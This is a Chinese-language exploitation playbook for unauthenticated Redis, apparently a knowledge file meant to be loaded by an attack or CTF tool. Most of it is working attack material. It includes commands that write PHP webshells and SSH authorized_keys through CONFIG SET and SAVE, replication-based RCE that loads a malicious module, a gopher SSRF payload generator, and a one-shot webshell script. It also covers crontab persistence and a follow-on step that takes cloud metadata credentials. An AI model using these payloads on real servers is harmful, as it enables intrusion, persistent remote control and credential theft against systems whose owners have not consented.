---
title: Redis 未授权访问利用
categories: ["web"]
topics: ["Redis 未授权", "CONFIG SET 写文件", "主从复制 RCE", "SSRF 打内网 Redis"]
signals: ["redis-cli -h", "CONFIG SET dir", "SLAVEOF", "gopher://", "-ERR unknown command"]
load_when: 遇到 6379 端口可直连、SSRF 可打内网端口、或响应中出现 redis_version 等 Redis 特征时
---

# Redis 未授权访问利用

> **适用版本**：Redis 2.8 – 7.x（主从复制 RCE 需 >= 4.0，MODULE LOAD 需 >= 4.0，Lua sandbox 加固见 7.0）
> **最后更新**：2026-12-06
> **覆盖**：未授权写入 webshell / SSH 公钥、主从复制 RCE、Lua 沙箱逃逸思路、信息收集、SSRF+gopher 报文构造
> **参考**：Redis 官方 SECURITY.md、Redis 7.0 release notes、redis-rogue-server 工具仓库

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：直接连 6379 返回 `-NOAUTH Authentication required.` 之外的任意响应，或 `redis-cli -h target ping` 返回 `PONG`。

5 分钟命令清单（bash）：

```bash
# 1. 端口与协议存活
nc -nv target 6379
redis-cli -h target -p 6379 ping          # 期望 PONG

# 2. 版本与信息（未授权时 INFO 直接可用）
redis-cli -h target info server | head -20
redis-cli -h target info keyspace         # 拿到 DB 编号与 key 数

# 3. 配置探测（比 INFO 更关键，决定能写哪）
redis-cli -h target config get dir
redis-cli -h target config get dbfilename
redis-cli -h target config get requirepass

# 4. 键空间内容
redis-cli -h target keys '*'
redis-cli -h target get <key>

# 5. 从 HTTP 侧判断是否可被 SSRF 触达
curl -s "http://target/ssrf?url=http://127.0.0.1:6379/"
```

| 现象 | 推断 |
| --- | --- |
| `PONG` 且 `CONFIG GET dir` 有返回 | 完全未授权，可直接写文件 |
| `-NOAUTH` | 有密码，需爆破或从其他配置文件/环境变量取 `requirepass` |
| `-DENIED Redis is running in protected mode` | protected-mode 开启且无 bind/密码，需从本机或加密码绕过 |
| `-ERR unknown command 'CONFIG'` | 命令被 rename-command 禁用，转 Lua/主从复制路线 |
| 6379 关闭但 HTTP 有 SSRF 且回显 | 走 gopher 构造原始 RESP 报文 |
| 连接后立即断开且无响应 | 可能是 sentinel 端口或防火墙 tarpit，换 26379 试 sentinel |

## 核心知识点

### CONFIG SET 写文件的三个前提

1. `CONFIG SET dir` 可改，且目标目录对 redis 进程用户（常见 `redis` / `www` / `root`）可写；
2. `CONFIG SET dbfilename` 可改，文件名可控（部分版本禁止含 `/`，但历史版本允许 `../`）；
3. 能触发落盘：`SAVE`（前台阻塞）、`BGSAVE`（后台 fork），或写入后等待周期性 RDB 保存。

关键点：RDB 是二进制格式，写入的 key/value 会被包裹在 RDB 头与校验中。因此 webshell 必须放在**纯文本兼容**的位置——即把 shell 内容作为 key 或 value 塞进 RDB，或用 `CONFIG SET dir` 指向 web 目录后配合 RDB 中字符串被原样保存的特性，让 webshell 前后被二进制包裹仍能被 PHP 解析（PHP 在 `<?php` 之前输出二进制乱码，但执行仍成立）。

### 写 webshell 的实际流程

```bash
redis-cli -h target config set dir /var/www/html
redis-cli -h target config set dbfilename shell.php
redis-cli -h target set x "<?php @eval(\$_POST['cmd']); ?>"
redis-cli -h target save
```

注意 shell 中 `$` 需转义或使用单引号包裹外层命令。写完后访问 `http://target/shell.php` 验证。RDB 二进制前缀不影响 PHP 执行（`<?php` 之后的代码正常解析），但若目标为 `.jsp` / `.aspx` 需注意文件头魔数校验。**已验证**：PHP 场景可用；**需实测**：Java 容器对 RDB 头字节的容忍度。

### 写 SSH 公钥

```bash
ssh-keygen -t rsa -f ./id_rsa -N ''
redis-cli -h target config set dir /root/.ssh
redis-cli -h target config set dbfilename authorized_keys
redis-cli -h target set x "\n\nssh-rsa AAAA...== kali@kali\n\n"
redis-cli -h target save
ssh -i ./id_rsa root@target
```

前提：redis 以 root 运行、`/root/.ssh` 存在且可写、SSH 允许公钥登录。若 `.ssh` 不存在，历史版本可用 `CONFIG SET dir /root/` + `dbfilename .ssh/authorized_keys` 制造目录（部分版本会因父目录不存在报错，**需实测**）。RDB 文件头会破坏首行公钥，因此在 key 内容前加两个换行让合法公钥落到独立行。

### 主从复制 RCE（SLAVEOF + MODULE LOAD）

原理：把目标 Redis 变为从节点，指向攻击者伪造的 master；攻击者回复 `FULLRESYNC` 并下发 RDB，其中携带恶意 `.so` 模块的二进制内容；随后下发 `MODULE LOAD ./exp.so` 加载模块，模块内导出 `RedisModule_OnLoad` 注册任意命令（常见 `system.exec`）。

```bash
# 攻击机
python3 redis-rogue-server.py --rhost target --rport 6379 --lhost 10.10.14.5 --lport 21000
# 工具会自动发 SLAVEOF、传 RDB、MODULE LOAD，然后给出交互 shell
```

手工等价步骤（**仅推测，需按版本实测**）：

```
SLAVEOF 10.10.14.5 21000
CONFIG SET dbfilename exp.so
MODULE LOAD ./exp.so
SLAVEOF NO ONE
```

前提：Redis >= 4.0、`MODULE` 命令未被 rename/disable、目标可出网到攻击机（或至少可连回指定 IP:PORT）。**踩坑**：若目标处于 protected-mode 且非本地连接，SLAVEOF 后被 master 拒绝同步；若目标在内网无法回连攻击机公网 IP，需用 SSRF 同网段跳板。

### Lua 沙箱逃逸思路

`EVAL` 默认在 Lua 沙箱中运行，`os` / `io` 库被移除，但历史版本存在多条逃逸路径：

- **CVE-2015-4335**（Redis < 2.8.21 / 3.0.2）：Lua 字节码未校验，可 `EVAL` 加载手工构造字节码，利用 `string.dump` + 篡改常量表调用 `os.execute`。
- **`redis.call` 递归**：通过 `EVAL` 内 `redis.call('eval', ...)` 嵌套改变运行上下文（多数版本已修补）。
- **`loadstring` 残留**：部分编译选项下 `loadstring` 可用，可绕过 `os` 过滤。

检测用：

```bash
redis-cli -h target eval "return redis.call('info')" 0
redis-cli -h target eval "return (redis.call('config','get','dir'))[1]" 0
```

能执行 `eval` 就已经可以为所欲为（Lua 内 `redis.call('config','set',...)` + `save`），沙箱逃逸主要用于**命令被 rename 禁用但 EVAL 未禁**的场景。**仅推测**：7.0 起 Lua 沙箱与 ACL 绑定更严，需实测目标版本。

### CONFIG GET 信息收集清单

```bash
for k in dir dbfilename requirepass masterauth maxmemory appendonly appendfilename \
         logfile pidfile unixsocket port bind protected-mode rename-command; do
  echo "== $k"; redis-cli -h target config get $k
done
```

高价值项：`dir`（决定写哪）、`dbfilename`、`logfile`（可写日志文件→写 shell）、`appendfilename`（AOF 写入）、`requirepass`（拿到明文密码后可横向）、`bind`/`protected-mode`（判断是否只允许本地）。

### SSRF 经 gopher 打 Redis 的报文构造

Redis 协议（RESP）纯文本，可用 gopher 直接投递。构造要点：

1. 每条命令形如 `*<参数个数>\r\n$<长度>\r\n<参数>\r\n...`；
2. 需用 `\r\n` 作为行分隔，URL 中需二次编码（`%0d%0a`），且 gopher 中 `_` 常被过滤需处理；
3. 一次 gopher 只能发一轮，因此多命令要拼接在同一个 payload 中（Redis 支持流水线）。

生成脚本：

```python
import urllib.parse
def resp(*args):
    out = f"*{len(args)}\r\n"
    for a in args:
        out += f"${len(a)}\r\n{a}\r\n"
    return out

payload = ""
payload += resp("config", "set", "dir", "/var/www/html")
payload += resp("config", "set", "dbfilename", "shell.php")
payload += resp("set", "x", "<?php @eval($_POST[cmd]);?>")
payload += resp("save")

enc = urllib.parse.quote(payload.replace("\r\n", "%0d%0a"), safe="")
print("gopher://127.0.0.1:6379/_" + enc)
```

常见坑：`$_POST[cmd]` 中引号在 URL 编码后仍可能被 WAF 拦；`gopher://` 长度限制（部分组件 8000 字符截断，可拆成多次请求或先缩短路径）；`_` 后第一个字符常被丢弃（gopher 规范），需在前面补一个占位符如 `%00`。

## 攻击链与解题流程

### Step 1：确认未授权并定位可利用面

**目的**：判断能否直接 `CONFIG SET`，还是必须走主从复制/SSRF。

**命令**：

```bash
redis-cli -h target -p 6379 ping
redis-cli -h target -p 6379 config get dir
redis-cli -h target -p 6379 info server | grep redis_version
```

**前提**：目标 6379 可从当前网络直连。

**失败分支**：返回 `NOAUTH` → 转密码爆破或找配置文件；返回 `unknown command CONFIG` → 走 Step 4 主从复制或走 Lua；连不上 → 用 SSRF 探测（Step 5）。

### Step 2：选择落点目录

**目的**：找到 redis 用户可写、且能被 Web 容器解析的目录。

**命令**：

```bash
# 已知 Web 根
redis-cli -h target config set dir /var/www/html
redis-cli -h target config set dbfilename shell.php
# 试探其他常见路径
redis-cli -h target config set dir /app/public
redis-cli -h target config set dir /usr/local/tomcat/webapps/ROOT
```

**前提**：需已知或猜测 Web 根目录；可通过报错信息（`ERR Changing directory: No such file or directory`）反推目录存在性。

**失败分支**：`ERR Changing directory` 说明目录不存在或不可写 → 换路径，或改用写 crontab（`/var/spool/cron/`）、写 `authorized_keys`（Step 3）。

### Step 3：写入并触发落盘

**目的**：落地文件并验证可执行。

**命令**：

```bash
redis-cli -h target set x "<?php system(\$_GET[0]);?>"
redis-cli -h target save
curl -s "http://target/shell.php?0=id"
```

**前提**：`dbfilename` 已设置为目标文件名，`dir` 指向可写 Web 目录。

**失败分支**：`save` 返回 `ERR` → 检查磁盘权限/磁盘满 → 换 `bgsave`；写入成功但访问 404 → 检查路径映射（可能是容器内路径）→ 换其他 Web 根；访问 500 → PHP 解析了但代码有语法问题，检查引号转义。

### Step 4：主从复制 RCE

**目的**：在无法写文件（无 Web 目录、无 root）时拿到命令执行。

**命令**：

```bash
python3 redis-rogue-server.py --rhost 10.0.0.7 --rport 6379 --lhost 10.0.0.5 --lport 21000
```

或手工用 `redis-cli` 依次执行 `SLAVEOF` / `CONFIG SET dbfilename exp.so` / `MODULE LOAD ./exp.so`。

**前提**：Redis >= 4.0；目标可回连攻击机；`MODULE` 未被禁用。

**失败分支**：`SLAVEOF` 成功但同步卡住 → 检查回连网络（NAT/防火墙）→ 用同网段跳板；`MODULE LOAD` 报 `Error loading module` → 模块编译的 Redis 版本 API 与目标不匹配 → 用 `RedisModules-ExecuteCommand` 分支版本重编；`unknown command MODULE` → 目标 < 4.0，退回写文件。

### Step 5：SSRF 经 gopher 投递

**目的**：在只能通过 HTTP 参数发起请求时打内网 Redis。

**命令**：用上文 Python 脚本生成 `gopher://127.0.0.1:6379/_...`，作为 `url=` 参数值发送，观察是否 302/200 且时间明显变长。

**前提**：存在 SSRF 且允许 `gopher` 协议（或可绕协议白名单）。

**失败分支**：只允许 `http` → 尝试 `http://127.0.0.1:6379/` 直接发 GET（Redis 会把 GET 当未知命令回 `-ERR unknown command 'GET'`，可用于确认端口开放但无法写）；协议被限 → 用 `dict://` 分条发送（`dict://127.0.0.1:6379/config:set:dir:/var/www/html`），但 dict 一次一条且不支持二进制，写 shell 困难，适合先 `CONFIG SET` 再配合其他手段。

## 常见变体与绕过

| 变体 | 说明 | 可用性 |
| --- | --- | --- |
| rename-command 禁用 CONFIG/EVAL | 仅剩 `INFO`/`SET`/`SAVE` 可用 | 用 `SET` + 周期 RDB 保存，或主从复制 |
| protected-mode = yes | 非本地连接被拒 | 需 SSRF 从本地发起，或找到 `requirepass` |
| ACL（Redis 6+）限制命令 | 当前用户仅有 `+@read` | 尝试 `AUTH` 其他用户，或从 `INFO` 泄露的 default 用户下手 |
| 写 crontab | `CONFIG SET dir /var/spool/cron/` + `dbfilename root` | 需 root 权限、cron 守护进程运行 |
| 写 `/etc/profile.d/` | 结合反弹 shell 脚本 | 需重启或重新登录触发 |
| 写 `~/.ssh/authorized_keys` | 见 Step 2 变体 | 需 root 且 .ssh 存在 |
| 日志文件注入 | `CONFIG SET logfile /var/www/html/x.php` 后触发日志写入 | Redis 6+ logfile 禁止写非 `.log` 后缀（**需实测**） |
| AOF 模式注入 | `appendonly yes` + `appendfilename` 可控 | 文件头为 `*2\r\n$6\r\nSELECT` 等文本，比 RDB 干净，更利于写 shell |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| redis-cli | 6.x / 7.x | 手工探测与命令投递 |
| redis-rogue-server | 最新 | 主从复制 RCE |
| RedisModules-ExecuteCommand | 最新 | 编译恶意 .so |
| Gopherus | 1.0+ | gopher payload 生成 |
| redis-ssrf | 最新 | SSRF 专用 payload 集 |
| nc / socat | 任意 | 原始协议交互 |

### 模板 A：一键写 webshell（bash）

```bash
#!/bin/bash
# usage: ./redis_shell.sh <host> <port> <webroot> <filename> <shellcode>
H=$1; P=${2:-6379}; DIR=$3; FN=$4; SHELL=$5
redis-cli -h "$H" -p "$P" config set dir "$DIR"
redis-cli -h "$H" -p "$P" config set dbfilename "$FN"
redis-cli -h "$H" -p "$P" set pwn "$SHELL"
redis-cli -h "$H" -p "$P" save
```

### 模板 B：gopher 全链路构造（Python）

```python
import urllib.parse, sys

def resp(*args):
    s = f"*{len(args)}\r\n".encode()
    for a in args:
        b = a.encode() if isinstance(a, str) else a
        s += b"$%d\r\n%s\r\n" % (len(b), b)
    return s

def build(host="127.0.0.1", port=6379, cmds=None):
    body = b"".join(resp(*c) for c in cmds)
    enc = urllib.parse.quote(body, safe="")
    return f"gopher://{host}:{port}/_%00{enc}"

if __name__ == "__main__":
    cmds = [
        ("config", "set", "dir", "/var/www/html"),
        ("config", "set", "dbfilename", "s.php"),
        ("set", "k", "<?php system($_GET[0]);?>"),
        ("save",),
    ]
    print(build(cmds=cmds))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| RDB 二进制头破坏 shell | 访问 shell 返回乱码或 500 | `xxd` 检查文件头是否 `REDIS`，PHP 仍可执行，但需确认文件后缀被解析 |
| 忘记 `save` | key 写入成功但文件未落盘 | 检查 `dir`/`dbfilename` 后重新 `save`，观察返回 `OK` |
| `dir` 与 `dbfilename` 顺序 | 先 `dbfilename` 后 `dir` 会在旧目录生成 | 始终先 `dir` 再 `dbfilename` |
| SSH 公钥被 RDB 头污染 | `ssh -i` 报 `invalid format` | 在公钥前加两个 `\n`，或改用 `AOF` 模式写入 |
| gopher `_` 后首字符丢失 | payload 少一个字符导致协议解析失败 | 在 `_` 后补 `%00` 或一个占位字符 |
| 命令被 rename | `CONFIG` 返回 unknown command | `redis-cli command list` 查剩余命令，或 `INFO` 找版本走主从复制 |
| 主从复制网络不通 | `SLAVEOF` 成功但 30s 无同步 | 在攻击机 `nc -lvnp 21000` 观察是否有回连 |

## 进阶方向

1. **Redis 7 ACL 精细化利用**：`ACL SETUSER` 被禁但可读 `INFO` 时，尝试从 `ACL WHOAMI`/`ACL LIST` 泄露的其他用户提权。
2. **Cluster 模式横向**：`CLUSTER NODES` 拿到内网 IP 列表，配合 `MIGRATE` 命令把 key 迁移到攻击者控制的 Redis。
3. **Sentinel 未授权**：26379 端口 `SENTINEL GET-MASTER-ADDR-BY-NAME` 可泄露 master 地址，`SENTINEL SET` 可改配置。
4. **RESP3 与 pipelining 探测**：用 `HELLO 3` 判断版本 >= 6，据版本选择不同 RCE 路径。
5. **云环境 metadata**：Redis 内 `CONFIG GET` 拿到凭据后打 169.254.169.254 获取实例角色临时凭证。

## 参考来源

1. Redis Security — https://redis.io/docs/management/security/（访问于 2026-12-06）
2. Redis 7.0 Release Notes — https://raw.githubusercontent.com/redis/redis/7.0/00-RELEASENOTES（访问于 2026-12-06）
3. redis-rogue-server — https://github.com/n0b0dyCN/redis-rogue-server（访问于 2026-12-06）
4. RedisModules-ExecuteCommand — https://github.com/n0b0dyCN/RedisModules-ExecuteCommand（访问于 2026-12-06）
5. CVE-2015-4335 Detail — https://nvd.nist.gov/vuln/detail/CVE-2015-4335（访问于 2026-12-06）
6. Gopherus — https://github.com/tarunkant/Gopherus（访问于 2026-12-06）
7. Redis Protocol Specification — https://redis.io/docs/reference/protocol-spec/（访问于 2026-12-06）
8. HackTricks Redis — https://book.hacktricks.xyz/network-services-pentesting/6379-pentesting-redis（访问于 2026-12-06）
9. Redis ACL — https://redis.io/docs/management/security/acl/（访问于 2026-12-06）
